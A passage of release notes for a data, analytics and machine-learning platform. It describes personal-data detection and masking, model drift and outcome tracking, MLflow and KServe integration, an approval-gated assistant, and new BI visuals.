  `gender_id`, still are), places of birth are their own kind, and a column
  of only true and false values holds none of it, gender aside. Also found:
  `Fax`, `MiddleName`, `ContactName`, `zip`, numbered columns (`address2`),
  PIN codes, Aadhaar, PAN and national insurance numbers. Columns already in
  the catalog are judged again on their next crawl (and, since R559, without
  one).
- **Quality findings quote no personal values** (R557). A failing `unique`,
  `accepted_values` or `range` check quoted up to three of the values it
  found ("e.g. "ann@…" ×2"), and the alert sent when a dataset's verdict
  changed carried that line to the owner's connected Slack, Teams and webhook
  channels. A finding on a column that holds personal data (judged from its
  values, else its name) now says how many rows and what the column holds,
  and quotes none; other columns keep their examples in the app. Alerts quote
  no values at all. Findings already stored keep their text; they are only
  ever shown to the dataset's owner.
- **No values of personal columns in the catalog** (R556). A crawl kept one
  sample of every column it profiled, and for numbers the lowest and highest
  values, including a column it had just marked as email addresses. The
  catalog can be shared read-only with people who cannot read the data, it
  kept the copy after the data was erased or masked, and AI docs sent the
  sample to the model. Now a column keeps no sample and no range when it is
  judged personal, tagged `pii`, masked by one of its owner's tag rules or
  table policies, or in a table under a row filter; its Sample reads
  "not kept". The database applies this on every write (a crawl, a published
  sheet, a tag saved in the panel), again when a rule is written later, and
  once to what was already kept. AI docs tells the model what such a column
  holds instead. A sheet published to the lakehouse is judged from the rows it
  reads, not only its column names.
- **Personal data in lake files, from their values** (R555). The catalog's
  crawl of a bucket marked personal columns from their names alone, while
  warehouse tables it profiles were judged from values since R521: a CSV whose
  `contact` column held email addresses went unmarked, and an
  `email_campaign_id` of numbers was marked. A CSV or JSON file is now judged
  from the sample the crawl already reads, and a Parquet file from the first
  200 rows of up to 40 of its text columns (one row group, not the file); other
  columns and unread formats keep the name check. The values read for the
  check are not kept, only the finding (a column's profile sample is unchanged).
  A column records that its verdict came from values (`pii_from_values`), so an
  unchanged file keeps it on an incremental crawl instead of being judged by
  name again, and an asset records that its values were read
  (`metadata.pii_values_read`), so a file crawled before this is read once
  more, within the crawl's sample budget. No migration.
- **Personal data in lakehouse shares** (R554). A table in a Delta Sharing
  share went out with whatever the table's policy and the share's own masks
  left visible, and those were chosen by column name: a `contact` column of
  email addresses reached recipients as it was. A few times a day the
  scheduler now samples up to 500 rows of each table in a share with a live
  token, as its owner, classifies the columns from their values (the same
  classifier shared datasets use), sees through what the share and the
  table's policy already mask, and suggests masking the rest to the share's
  owner in the approvals inbox. Approving masks them in that share from the
  recipients' next read and drops the old snapshots; a column suggested once
  is never suggested again. The Shares dialog can also mask more columns of a
  shared table in place, through the same audited action (masks only grow
  there). `/lakehouse?open=share:<id>` opens the Shares dialog on one share.
  No migration.
- **The assistant can ask to run or pause something** (R553). Asked to run
  one of the reader's own workflows or pipelines now, or to pause or resume
  its schedule, the assistant proposes it with a new `propose_action` tool:
  the proposal waits in the reader's approvals inbox, worded from fixed words
  and the thing's name, and nothing happens until they approve it. Only the
  owner's own things (a shared one is refused), only on the signed-in
  reader's token (never a headless run), carried out once as the owner after
  checking the thing again as it is then; a resumed schedule restarts from its
  next time, not a missed one. Both steps are audited
  (`assistant.action.proposed`, `assistant.action.applied`). No migration.
- **Ask the assistant about one of your things** (R552). Type `@` in the
  assistant panel to mention a model, dataset, dashboard, workflow, agent or
  anything else search finds, and it reads that thing as you (row-level
  security decides) to answer about it: a model's production version and
  health, a dataset's columns and rows, a dashboard's pages and visual
  titles, a workflow's steps and last run. It reads a named list of columns
  per kind, never a credential, an agent's instructions, a pipeline's code
  or a dashboard's data, and what it reads is framed as data, not
  instructions. The thing open on the page is read the same way. No
  migration.
- **Outcomes for online predictions** (R551). A prediction asked for through
  the API left no table to join, so a model answering online could never be
  measured against what really happened. `POST /api/ml/outcomes` reports the
  real answer for rows of a prediction, against its `prediction_id`, by the
  key that asked for it. Every hour a version with new answers is measured
  over its last 30 days of them (from 50) with the model's own metric, listed
  on the Accuracy tab beside batch runs and part of the model's health; decay
  is alerted like a batch run's and may start a pipeline, but only on the
  owner's own keys' answers.
- **Machine-learning settings in the UI** (R550). The explanation and
  reason-code limits, the accuracy sweep, the ML API rate limit, endpoint
  autoscaling, the MLflow import cap and the two endpoint caps are edited
  under Admin → Developer runtime, where they could only be set in `.env`;
  a value saved there wins, as for every other setting. Each field says
  whether its value was saved on the page, comes from the environment (and
  which variable) or is built in; a save writes only what was changed, Reset
  clears a saved value, and every change is audited as
  `runtime.settings.update`. Serving and cluster wiring (`ML_SERVING_BACKEND`,
  `KSERVE_*`, the GPU node rules) stays in the environment and is shown
  read-only. The settings read is `select *`, so a column a pending
  migration adds can no longer fail the whole read.
- **Missing inputs** (R549). Drift measures the values that arrived, so a
  feed that stopped sending a field read as stable while every row was scored
  on a filled-in value. Each feature is now counted for how often it arrives
  with no usable value against how often it was empty in training (newly
  recorded by every training run), on batch runs and on live traffic; one
  ten points above training is named on the Live traffic card and on the run,
  the owner is told (`ml.inputs.missing`), and it is part of the model's
  health. It starts no pipeline: retraining does not mend a feed. Versions
  trained before it are named only when a feature all but stopped arriving.
  A category with fewer than ten values in the rows is no longer measured for
  drift, as a number already was: an empty one used to read as all "other"
  and raise a drift alert (a PSI of 17 in the UI test).
- **Drift over time** (R548). The model's Predictions tab draws the last 90
  days of drift: each batch run's PSI and each day's live-traffic PSI against
  the alert threshold, the highest of a day rather than an average, with a
  sentence saying what was measured and how many days crossed the line.
- **Forecasts with known-ahead drivers** (R547). **Known ahead** in the
  wizard names up to ten number columns already planned for the periods ahead
  (a price, a promotion flag, a holiday count); their planned values sit in
  rows past the last actual, with the target empty. Two methods use them
  (the lag model, and a straight line through time and the drivers), and the
  backtest decides whether they serve: the model page says what they were
  worth. A period with no planned value takes the last known one, and the
  version says how many; with none planned at all the drivers are not used.
  No migration: a forecast's feature columns are its drivers.
- **Live traffic in a model's health** (R546). A drifted live-traffic verdict
  from the last two days is listed under ML operations → Needs a look (opening
  the Predictions tab) and travels with the model to agents, the AI Analyst
  and the Playground, beside batch drift and accuracy. Only the headline and
  its PSI travel; which features moved stays on the owner's card.
- **Drift on live traffic** (R545).
  - **Online requests are measured.** A warm endpoint, the API and the
    playground answer a few rows at a time, so their drift was never measured.
    Each request now keeps the counts of its rows against the training bins,
    and a day of them is measured with the batch formula (held to the batch
    program's own figures by a fixture).
  - **No values kept.** Only counts per training bin or training category.
  - **Predictions tab → Live traffic**, per version, from 200 rows; the
    owner's only.
  - **Checked every hour.** Above the drift threshold the owner is told once a
    day per version, and a pipeline set to start on the model's drift starts
    when the owner's own requests drifted too.
- **Pipelines that start when a model alerts** (R544).
  - **Also start when a model alerts**, in a workflow's settings, picks models
    and alerts (drift, scoring worse than training). The alert then starts
    the workflow, and its notification says what it started.
  - **Guarded against runaway starts.** Only the owner's own runs, scored by
    the version in production, start anything; each alert starts a workflow
    once, and an atomic wait (24 hours unless set) stands between alert
    starts.
  - **Visible where you look.** The settings show the last alert and what came
    of it; the model's Automation tab lists the workflows that answer it; the
    run history and ML pipelines say a run was started by an alert.
  - **In the repository too**, as `onAlert`, with each model's name.
- **Notebooks from your repository** (R543).
  - **Import from repo** on the Developer workspace makes a notebook from a
    file in the connected repository. It reads a `.py` with `# %%` cells (as
    other editors write them), a plain script, or a Jupyter `.ipynb`.
  - **Committed back in its own format.** An imported notebook stays linked to
    its file, and Commit writes it back there without outputs.
  - **Update from repo** says what changed in the file at the head of the
    branch, then applies that commit.
  - **Restore reads `.ipynb` too.**
- **Promote model and Deploy model steps** (R542). An ML pipeline can finish
  what its retrain starts.
  - **Promote model** puts the newest trained version into production. By
    default it does so only when the version beats production on the model's
    main score; otherwise production is kept and the step still succeeds.
  - **On a model with approvers it asks them**, and waits until the version is
    production. It reads the model, never the request.
  - **Deploy model** serves production on the model's endpoint (starting it or
    moving it to the production version). It can also try the newest version
    as a canary (1% to 50% of requests) or a shadow.
  - ML pipelines lists the models these steps name. A pipeline saved to a
    repository writes their configuration beside it.
- **ML pipelines in your own GitHub or GitLab repository** (R541).
  - **Integrations → Git repository** connects the repository once: provider,
    repository, branch, folder and a token from Secrets, with **Save and
    check**. It lists what lives there. Before, the settings were reachable
    only from BI's admin menu.
  - Each pipeline's **Repository** menu on ML pipelines:
    - **Save to repo** commits it as `ml/pipelines/<name>.json`, with each of
      its models' configuration in `ml/models/`.
    - **Update from repo** previews what would change, then applies the
      commit it previewed.
    - **Deploy from CI** gives a GitHub Actions or GitLab CI job and creates
      the trigger token.
  - **Import from repo** makes a pipeline from a file, paused.
  - Each pipeline names its file, its last sync and its commit, and shows
    **Changed here since** after an edit on the platform.
  - **Targets in another workspace.** A file names what each step points at
    as well as its id, so another workspace finds its own by name.
  - **The same rules as Save.** Update, import and a CI deploy all write
    through the editor's Save path.
  - **What is never written:** a key typed into a header (refused until it
    names a secret), data, and approvers' identities.
  - **`POST /api/workflows/run`** takes `sync: true` with a `ref`, and
    deploys only a commit on the connected branch. `run: false` deploys
    without running.
- **ML pipelines, and Kubeflow Pipelines** (R540). **Data science → ML
  pipelines** (under Deploy) lists the workflows that train, score or run a
  Kubeflow pipeline: their steps in order, the models they touch, how they
  start, their last run and recent runs, with **Run now**.
  - **New ML pipeline** creates one that retrains and then scores, opened in
    the workflow editor to pick each step's schedule. One orchestrator: an ML
    pipeline is a workflow, with its schedule, retries, approvals and history.
  - A Kubeflow Pipelines server is a connection under Integrations → Kubeflow
    (its address, a bearer token from Secrets, and a namespace on a multi-user
    Kubeflow), tested against its health and pipeline list.
  - A **Kubeflow pipeline** step runs one of its pipelines, a chosen version or
    the newest. Each input the version declares gets a value, typed the way
    the pipeline declared it, and `{{params.x}}` works in the values. The step
    waits for the run, names the step that failed when it fails (Kubeflow
    2.18 gives no reason over its API; the step's log has it), and the run
    view opens the run in Kubeflow. Measured against a real Kubeflow
    Pipelines 2.18.0.
  - ML operations lists pipeline runs beside jobs, and a pipeline run that
    failed this week under Needs a look.
- **Model serving and ML operations, and a full Data science menu** (R538).
  Data science lists ML Models, Experiments, Feature views, Model serving,
  ML operations and the Developer workspace. Experiments and Feature views
  were tabs of ML Models, and an old `?tab=` link lands on their pages.
  - **Model serving:** every endpoint across the models you can see. The
    version it serves (and whether it is behind production), how its traffic
    splits between versions, its copies and where they run, its requests and
    when it was last called. The ones that need a look come first, and
    production versions with no endpoint are named.
  - **ML operations:**
    - failures from the last seven days, with their reasons;
    - endpoints in trouble and schedules that failed;
    - drift and accuracy alerts;
    - what is running, including a job waiting for a GPU node;
    - what is scheduled, and what just finished.
  - A model page opens on the tab a row links to (`?tab=`).
- **GPU training** (R537). With Training GPUs above 0, a classification or
  regression search adds XGBoost and trains it on the sandbox's GPU. Only the
  sandbox that runs XGBoost asks for a GPU. Imports, forecasts, the other
  candidates and predictions never do; before, every training sandbox asked
  for one and nothing used it.
  - Before reading a row, the sandbox checks what it was given: what
    `nvidia-smi` lists, then a tiny fit on the GPU, because XGBoost falls back
    to the CPU with only a warning. The log names the GPU.
  - When the GPU cannot be used, training runs on the CPU and the version
    says why.
  - The model is saved to answer on a CPU, so serving needs no GPU. The
    leaderboard marks the XGBoost row GPU or CPU, and the Lineage card says
    what the sandbox had.
  - The runtime image carries XGBoost's CUDA 12 build (3.4.1, without NCCL,
    which only multi-GPU training loads), so one image serves both kinds of
    sandbox.
  - On EKS, `gpu_node_max` adds a GPU node pool that scales from zero, with
    the NVIDIA device plugin. `deploy/aws/scripts/gpu-preflight.sh` checks the
    account's GPU quota first. A Kubernetes job waiting for a GPU node says
    so in its log, and a Docker host without an NVIDIA runtime says what to
    install. On a real GPU it is still untested; docs/deploy/AWS.md has the
    checklist.
- **Models saved as skops import** (R536). MLflow 3 saves a scikit-learn
  model as skops unless told otherwise, and import took only pickles, so a
  model logged the usual way was refused. A skops file is now opened type by
  type in the sandbox, never unpickled. Beyond the types skops trusts itself,
  the platform admits classes scikit-learn defines (looked up and checked to
  be the class named, so a re-exported name is not enough) and LightGBM's
  scikit-learn estimators. It refuses anything else by name, functions
  included. The file's own `skops_trusted_types` is recorded and never used.
  A file said to be skops that is not a skops archive is refused before it is
  staged. The version's page names the types admitted. The runtime image
  installs `skops` 0.16.0; an older image installs it when a skops import
  first needs it.
- **Import from an MLflow server** (R535). **From an MLflow server** on a
  model's Versions tab takes a registered model's version (chosen by number or
  shown by alias) from one of your MLflow connections and imports it as the
  next version. Only its `MLmodel` and the model file it names are read,
  counted against `ML_IMPORT_MAX_MB`, and they go through the R533 zip import
  unchanged (the model is opened only in a sandbox). The version records where
  it came from. A model kept in a store the app does not read is refused in
  words.
- **Models tracked on an MLflow server** (R534). An MLflow tracking server is
  a connection under Integrations → MLflow (no sign-in, a token, or a username
  and password from Secrets). A model tracked on one sends each version that
  becomes ready as a run with its parameters, metrics and provenance tags, its
  model folder as the run's `model` artifact, and a version of a registered
  model whose alias follows production here. Sent by the app, never by model
  code, through the outbound URL guard and without following redirects; a
  sync that does not finish never fails training or a promotion, says why on
  the version and is retried in the same run. Owner only; audited as
  `ml.mlflow.*`. Migration `20261202000000_mlflow_tracking.sql` (the
  `mlflow` connection type and the `tracking` columns).
- **MLflow export and import** (R533). Any ready version of a model that
  scores rows exports, from its Versions tab, as a zipped MLflow model:
  `MLmodel` with the input signature, the version's own artifact (its digest
  checked out and on load), a loader that scores through the same program
  this platform runs, and `requirements.txt` pinned to the libraries the
  version was trained with. A scikit-learn MLflow model (or one exported from
  here) imports as the next version: the app reads only the zip's listing and
  `MLmodel`, stages the model file in the lake, and a job opens it in a
  sandbox, checks it, and writes the version's artifact. A classifier's
  decision line travels both ways, as the signature's `decision_threshold`
  and `positive_label` params, so an exported model answers at the same line
  as here and a call can move it. A model exported from here comes back byte
  for byte, line included. Training now records the Python and
  library versions on every version (`config.runtime`). Owner only, both
  ways; audited as `ml.export` and `ml.import.*`. `ML_IMPORT_MAX_MB` (500)
  bounds an upload.
- **Warm model endpoints scaled by Kubernetes, on KServe** (R532). With
  `ML_SERVING_BACKEND=kserve` (the Helm chart's `serving.kserve.enabled`) a
  deployed model is a KServe InferenceService, and the cluster scales its
  pods: an HPA on CPU or memory in Standard mode, requests and scale to zero
  in Knative mode, the node autoscaler underneath. Pods run the same scorer
  and ask the app for their own model (`/api/ml/serving/bundle` and
  `/artifact`), proving which endpoint they are with that endpoint's port
  token, kept in a Secret beside it; they hold no storage credential, cloud
  role or Kubernetes access, since a pod runs the model's own code. The chart
  lets predictors reach the app and nothing else. Each installer turns it
  on: `SERVING=kserve bash scripts/setup-k8s.sh` and the EKS root's
  `serving_kserve = true` also install cert-manager and KServe v0.21.0;
  the Helm chart takes `serving.kserve.enabled=true`. The
  Deployment panel shows the pods serving and why others are not
  (no node with room, an image not pulled, a model that would not load, in
  the scorer's own words); min and max become the pod range at once. A sweep
  deletes any InferenceService a failed delete left behind, limited by a
  label to the installation that made it. `deploy/kind/kserve/run.sh` tries
  it all on a laptop. Works the same on EKS, GKE, AKS and OKE.
- **Query history: every query run for you, and what it cost** (R531). Data
  engineering → Query history lists the queries you ran and those run on
  your behalf (dashboards, agents, the AI Analyst, schedules, data monitors,
  metrics, sheets, data prep), each with what it was for, the engine and
  connection, time, rows, the data the engine read where it says, and a
  cost. Athena and BigQuery are priced from the bytes they report, at list
  price unless `QUERY_COST_ATHENA_USD_PER_TB` or
  `QUERY_COST_BIGQUERY_USD_PER_TIB` is set; the lakehouse adds the model cost
  of its `ai_*` functions; engines billed by the hour show no amount. Totals
  for the period, filters, search, sorting by cost, time or data read, and
  "Open in workbench", which writes the query in without running it. The
  server alone writes the history, at the places every query passes, so no
  one can edit or delete what a query cost.
- **Templates: every ready-made starting point in one place** (R530).
  Overview → Templates lists the swarm, agent, MCP server, skill, pipeline,
  API connector, workbook, notebook and ontology templates, read from the
  lists beside each page, so a template added to a page appears here too.
  Search it, or filter by kind. Each card says what the template needs and
  what Use does, and opens it on its own page. Nothing is made until you say
  so there: a draft to save, a dialog to press Create in, or a question
  first for the two that make things at once (an agent, the ontology
  sample). The New menu links to it. Any list page now reads
  `?new=1&template=<id>` to start a new one from that template.
- **Agent templates can be used again** (R530). The five agent templates had
  no page since the old one was removed; Use on one asks first, makes the
  agent with its knowledge base and documents, and opens it to chat. Using
  one a second time opens the agent it made, as you left it, instead of
  writing the template over your changes.
- **Learn: tutorials done in the app, and What's new** (R529). Six short
  tutorials on the sample data, from asking the AI Analyst a question to
  putting a forecast in production and answering a swarm's approval. A
  step ticks when what it asks for exists, worked out on the server from
  what you made since starting the tutorial, so nothing can be ticked by
  hand. A guide in the corner of every page says the next step in that
  page's words, with a button that goes there; it folds away, and closing
  it puts the tutorial away until it is resumed. Each tutorial says what
  it needs (a model, the lakehouse) before it is started. What's new, on
  the same page, lists what changed in the app with a link to each, and a
  dot beside Learn says when there is something not yet seen. A link can
  now open a given tab of Integrations (`/integrations?tab=apps`).
- **Any REST API, and a connector toolkit** (R528). A connector can now be
  described instead of written: one https host, where the key goes, and one
  stream per list with its path, its records, how to page and, where the API
  can, how to ask for what changed. It syncs like the built-in apps
  (datasets, schedules, incremental streams), checked as you type and again
  before every request, every request on its one host, the key picked from
  your secrets and never part of the connector. **Start from** offers
  templates: GitHub repository, run against the live API, and Pipedrive and
  Mailchimp, built from their published references. A template is two files
  (`npm run connector:new`), tested against recorded responses through the
  real engine, and run against a real account with `npm run connector:check`
  before it is marked as run live. **Preview** on any stream of any app shows
  its first rows before a sync.
- **Models proposed in chat, trained on your yes; where a model reads and
  feeds; one place to compare runs** (R527). An agent with the new
  **Propose ML models** tool suggests a model when asked; the proposal is
  checked against the table's real columns as you, waits in the approvals
  inbox saying what approving would do, and trains through the wizard's own
  path only when approved, after checking the table again. A model's
  Overview tab now says what it reads (its table and any table its
  preparation joins in) and what uses it (prediction tables, dashboards
  drawing its forecast, agents, schedules, pipelines), and a lakehouse
  table's catalog entry names the models that train on it, score it or
  write predictions into it. **ML Models → Experiments** lists every version
  trained here beside the runs logged from notebooks, on the same score
  columns, and the tab can be linked to (`/ml?tab=experiments`).
- **A data monitor can be changed after it is made.** A pencil on each row
  of Data monitors opens the check with everything filled in: what it
  reads, its thresholds, schedule, severity and name change; its table and
  kind stay. A column the list no longer offers (text under a freshness
  check, or one the table dropped) is shown and named, not hidden behind
  "Pick a column". Before, a check on the wrong column could only be
  deleted and made again, losing its history.
- **Forecasts per series, chosen over three windows** (R526). A forecasting
  model may name a column to **Forecast each** of its values (a region, a
  product): each gets its own winning method beside the total, the 25
  largest by volume one by one. The model page picks the total or a series;
  the API and the agent tool take a `series` and list the ones there are; a
  dashboard chart can attach one series and its refresh keeps it. Every
  method is now scored over up to three backtest windows instead of one
  holdout, the gradient-boosting candidate sees the calendar (weekday, month,
  hour, quarter), and the band comes from all the windows' errors. A retrain
  can change **Periods ahead**: the app said to retrain with a different
  horizon, and a retrain could not take one. The trainer's forecasting code
  now runs for real in a test (with pandas and statsmodels, or in the
  sandbox image), not only as text.
- **Fixes for what keeps failing** (R525). On the Runs page, a data monitor
  check or a pipeline run that needs a look has **Suggest a fix**: it reads
  the recent runs, and the columns of the table a check reads, says why it
  failed, and offers the change that fixes it when there is one. A freshness
  check reading a column that holds no dates is pointed at the table's date
  or time column (or paused when there is none); a check or pipeline that
  failed the same way three runs in a row can be paused. Nothing is offered
  for an outage or for a check alerting on the data. The change is made by
  one server function that checks ownership and the table as it is now, and
  is audited. A few times a day the scheduler offers the same fixes in the
  approvals inbox and the bell, with what each rests on ("The last 12 runs
  failed the same way"); approving makes the change once, rejecting means
  that change is not offered again.
- **Personal data, found from what a column holds** (R521). A dataset's page
  says which columns look personal and how it knows: from the values where
  they have a shape (email addresses, phone numbers, card numbers and IBANs
  with their checksums, ID numbers, IP addresses, keys), from the name where
  they do not (people's names, postal addresses, dates of birth, pay), and
  from free text that mentions one. "48 of 50 values are email addresses."
  The patterns are the guardrails' own. For the owner each personal column
  says how many grants can read it, and **Hide from shares…** hides the
  columns chosen from every grant on the dataset: it only ever narrows a
  share, so the owner may do it to a grant an administrator made, and it is
  audited. A few times a day the scheduler looks at every shared dataset and,
  when a grant can read a personal column, asks the owner in the approvals
  inbox (and the bell). Approving runs the same action, checked against who
  owns the dataset, not what the approval row says; rejecting means you are
  not asked about those columns again. The catalog's crawl classifies the
  warehouse tables it profiles from their sampled values too, and says why a
  column is flagged.
- **Runs: everything that ran for you, in one list** (R520). **Overview →
  Runs** (G then R) lists pipeline, workflow and swarm runs, scheduled report
  and dashboard emails, model training and batch predictions, notebook runs,
  SQL model runs, data monitor checks and evaluations, newest first and
  grouped by day, in one set of words: each says how it was started, how
  long it took, what it cost where known, and why it failed in one line.
  **Needs a look** shows what failed, partly failed or alerted, **Not finished**
  what is queued, running or waiting for an approval; **Ask about
  this** hands a failure to the assistant. Scheduled work that keeps only
  its latest result (data-prep refreshes, scheduled analyses, dashboard
  refreshes) is listed and marked so. The Dashboard's "Recent runs" card,
  which listed model calls, is now called **Recent model calls**.
- **A page for every dataset** (R519). Search, My work and the catalog's
  drawer open a dataset on a page of its own: one plain verdict on whether
  it can be trusted today and the facts behind it (when its rows were last
  loaded, whether its checks pass, where its rows come from, what is built
  on it), a sample, what each column holds, its checks and versions, how its
  columns changed, and who can read it. The owner now sees every grant on
  their dataset, with the rows it allows and the columns it hides; someone
  it is shared with sees whether their access leaves anything out, never
  what. Deleting a dataset and its page read one lookup of what uses it,
  which now also counts semantic models linked by id, AI analysts and
  agents.
- **An assistant beside every page** (R518). **Assistant** in the top bar
  (Ctrl/⌘ J) opens a panel that knows the page you are on and the thing open
  on it. It answers how-to questions from this handbook and links the
  section it used, finds your own things by name and links them, and points
  you to the page whose own AI does a piece of work (Ask AI in a workbook,
  the AI analyst tab on a dashboard). It reads and explains; it changes
  nothing. It runs on the workspace's default model under your model rules
  and AI budget. The conversation follows you between pages and is
  forgotten when the tab closes.
- **Trash with restore** (R516). Deleting an agent, swarm, dashboard, report,
  workbook, notebook, workflow, prompt, skill, evaluation set, semantic
  model, SQL model, data monitor, AI analyst or embed moves it to
  **Overview → Trash** for 30 days, with its versions, schedules, run history
  and shares. The message that says so has an **Undo**; the Trash page
  restores it with the same address, deletes one thing for good, or empties
  the trash. After 30 days an entry is deleted by itself. A restore that
  meets a name or link taken since says so and keeps the entry. Datasets,
  knowledge bases, ML models, MCP projects and connections, ETL pipelines and
  lakehouse tables are still deleted at once: each also removes something
  outside the database. The copy is held where no page can read it, and only
  its owner can restore it. Every delete on these pages now checks it
  happened: one refused by the database used to report success.
- **My work: recent, favourites and shared with you** (R515). A new page,
  **Overview → My work**, lists your things from every page in one place:
  what you opened and changed last, what you starred, and what other people
  shared with you, each narrowed to one kind with a chip. A star beside a name
  makes it a favourite; the star is in search results, on the rows and cards
  of the list pages and beside the title of an open dashboard, report,
  workbook, model, notebook, ontology or MCP project. A page of cards or a
  table with something starred shows a **Favourites** chip that narrows it to
  them.
  Search (Ctrl K) now opens on up to five favourites and the five things you
  opened last, and puts a favourite ahead of an equally good match. What you
  opened is kept for you alone and **Clear what I opened** forgets it. Needs
  migration `20261121000000_object_marks.sql`. Until it is applied the app
  says the database is behind and how to bring it up to date, and the stars
  are left out.
- **A menu grouped by job** (R514). The left menu has a group for each kind of
  work. The fourteen pages that were under one heading are now three groups:
  **Data engineering** (Data Catalog, ETL Pipelines, Lakehouse, SQL Models,
  Workflows, Data monitors), **Analysis** (Semantic Layer, Metrics, Enterprise
  Ontology, Sheets, AI Analyst, BI Workspace) and **Data science** (ML Models,
  Developer workspace). Library and Experiment now sit straight after Build.
  Pointing at a group says what it is for. The page you are on is scrolled
  into view in the menu however you reached it.
- **A page named in full comes first in search** (R514). Typing _Knowledge
  Base_ and pressing Enter opens that page; it used to open whatever of your
  work mentioned one. Your own work with that exact name still comes first.
  A renamed page's old name counts as its name, so _Model Registry_ and Enter
  opens the AI Model Catalog.
- **Search finds your work, not only pages** (R513). The search box (Ctrl K,
  or ⌘ K) now lists your agents, swarms, knowledge bases, datasets, lakehouse
  tables, pipelines, semantic models and metrics, dashboards, reports,
  workbooks, notebooks, ML models, workflows, analysts and saved analyses by
  name, and opens the one you choose. _sales_ finds `saas_sales`: words match
  where a name is split. It reads names and descriptions only, and lists what
  each page would show you — your own work, what was shared with you, and the
  samples. **See all results** opens a search page that groups matches by
  kind and can be bookmarked; with nothing typed it shows everything you
  have, by kind. Lakehouse tables can arrive after the rest; until they do,
  search says it is still reading them.
- **One "New" menu for everything** (R513). **New** in the top bar lists every
  kind of thing that can be started, grouped by what it is for; search offers
  the same list (_new report_). It replaces a menu of three and a second list
  of five that disagreed.
- **Links that open one object** (R513). Every list page opens one of its
  objects from `?open=<id>` and starts a new one from `?new=1`, so a result,
  a bookmark or a link pasted to a colleague lands on the object itself.
- **Dashboards sent on a schedule** (R510). In a dashboard, **Export**, then
  **Email on a schedule**, emails the dashboard as a PDF, with the same timing,
  recipients, parameter values, Preview PDF and delivery log as a report's
  schedule. Choose every page or some. Each page prints on landscape sheets
  with its cards where they are on the screen; a sheet breaks only between
  cards, and cards a little taller than a sheet are shrunk onto it rather
  than leave it nearly blank. Every widget's query runs again as the owner
  for the copy, and tables keep their header and total. The PDF is white
  paper: a colour chosen for a dark canvas that would not read on white
  prints in ink. Needs migration `20261119000000`.

- **Every visual in scheduled PDFs** (R511). Cards, range, word cloud,
  pictogram, small multiples, bar race and point map used to print "drawn in
  the app only". They are now laid out for paper from the same rows: a card's
  photos and badges are printed, a bar race prints its last frame, and a point
  map has street tiles under it when the install names a tile server. Only the
  ontology map is left to the app.

- **SVG pictures in PDFs** (R510). A picture kept as an SVG, in a report or on
  a dashboard, prints as sharp lines and text instead of "shown in the app
  only", and a report's picture can now be an SVG you choose. A scheduled
  PDF leaves a chart's zoom slider out and shows its whole range.

- **Reports sent on a schedule** (R509). A paginated report can be emailed as
  a PDF attachment every day, on weekdays, weekly or monthly, at a local hour
  in a time zone. The server runs every block's query as the report's owner.
  It draws the charts as vectors from the same chart component the app uses,
  with their legends, KPIs, pivots and narratives. A date parameter can be
  relative ("first day of last month"), worked out on the day it runs.
  **Preview PDF**, **Send to me** and **Send now** use the same path as the
  schedule, and every send is recorded. Recipients are accounts on the
  install, or addresses in the domains an administrator lists in the new
  `REPORT_EMAIL_DOMAINS` setting. Needs migration `20261118000000`.

- **Reports that run with parameters, with fields, pictures and barcodes**
  (R508). A report takes parameters (text, date, number or a list), chosen in
  a bar above its pages, and its blocks read them as `{{name}}` in their SQL,
  text, header and footer. Fields and Table blocks can run a query of their
  own. A **Fields** block prints one record as label and value pairs, a
  **Picture** block prints a logo, and a **Barcode** block prints Code 128 or
  a QR code. The PDF draws them all as text and shapes, and breaks across
  pages where the preview does.

- **BI: the AI can choose every visual** (R507). Generate Entire Dashboard,
  the AI Analyst, Visual BI in chat and an embedded agent's chat now choose
  from every visual the builder offers except Controls and Ontology: pareto,
  calendar, small multiples, pictogram, radial bars, start to finish, rank
  over time, point and filled maps, pins on a road, cards, and combos and
  pivots with several measures, with their options. The planner phrases each
  question for the visual it plans, and a governed dashboard takes 29 shapes
  instead of 6.

- **BI: combos and pivots with several measures, maps of US states** (R506).
  - A **combo** takes more values: each is drawn as bars or a line, the bars
    can stack, and the lines can share the bars' axis.
  - A **pivot** takes more values: every column heading spans one column per
    value, and **Value formats** gives each its title, number format, colours
    and icons.
  - A filled map or bubble map draws **US states**, matched by name, postal,
    ISO or FIPS code, with Alaska and Hawaii inset. **Map of** picks countries
    or states, or leaves the map to choose from the values.

- **BI: 100% stacks, legend placement, notes on charts, treemaps coloured by a
  measure** (R505).
  - **Show as 100%** makes every column, bar or stacked area reach the top,
    each part its share; the tooltip gives the share and the value.
  - **Legend** sits below, above or to the right of a chart, or is hidden.
  - **Notes on the chart** pin up to ten lines of text to x values on column,
    line and area charts, above the highest mark there; notes side by side
    take separate rows.
  - **Colour tiles by** colours a treemap by a second measure, low to high or
    split at zero, with a key under it. A `#rrggbb` column can colour the
    tiles instead.

- **BI: clicks that open a page, titles that say what is picked, Top N**
  (R503).
  - **Click action…** in a widget's menu: a click can open another page
    filtered to the clicked value (a station's own page) or open a link built
    from it, as well as filter the page it is on. Pareto bars, points on a
    point map and text cells in a table now take clicks too; a table's text
    cells are buttons, so Tab and Enter work as well.
  - Titles and text widgets fill in `{{rider}}` (a parameter's picked value)
    and `{{selected|every station}}` (what a click picked).
  - `[Back](#page=Overview)` in a text widget or an image's link goes to that
    page.
  - Parameters can be a **number box** or a **slider**, with a lowest and
    highest value and a step, so `LIMIT {{top_n}}` makes a Top N chart.

  Shared links and embeds follow click actions and page links as well. Links
  open only for `https://` and `http://` addresses.

- **BI: Pareto, calendar, small multiples and pictogram** (R502), bringing the
  visuals to 38.
  - **Pareto** sorts bars largest first under the running share of the total
    and a line at 80%, with a sentence saying how many rows make up 80%.
  - **Calendar** shades one square per day, a column per week.
  - **Small multiples** repeats one line or column chart per value of a field,
    every panel on the same scale.
  - **Pictogram** draws rows of pictures, each worth a round unit.

  Line charts gain a **moving average**. Lines and columns gain a **log
  scale** and a **zoom bar** that shows part of the range without fetching the
  data again.

- **BI: parameters, point maps, pins on a road** (R501). A dashboard can
  define parameters, picked from a radio list, a dropdown or a date, that
  widget SQL reads as `{{name}}`. The query re-runs when a value changes, so a
  date range or a rider group reaches widgets whose rows are already totals,
  which a filter cannot. Values go in as literals and only as one of the
  owner's choices or a real date; anything else becomes the default.
  Refreshes, schedules and alerts run at the defaults. People a dashboard is
  shared with change them through Direct-query widgets, which the server runs
  as the owner.
  - A **Controls** visual places parameters on the canvas.
  - **Point map** places rows by latitude and longitude, coloured by a
    category, sized by a measure, with zoom and pan.
  - **Pins on a road** draws one pin per row along a winding road.

  Those three visuals bring the total to 34. Narratives gain **Figures in a
  sentence**, a colour for their figures and an option to drop the lightbulb.
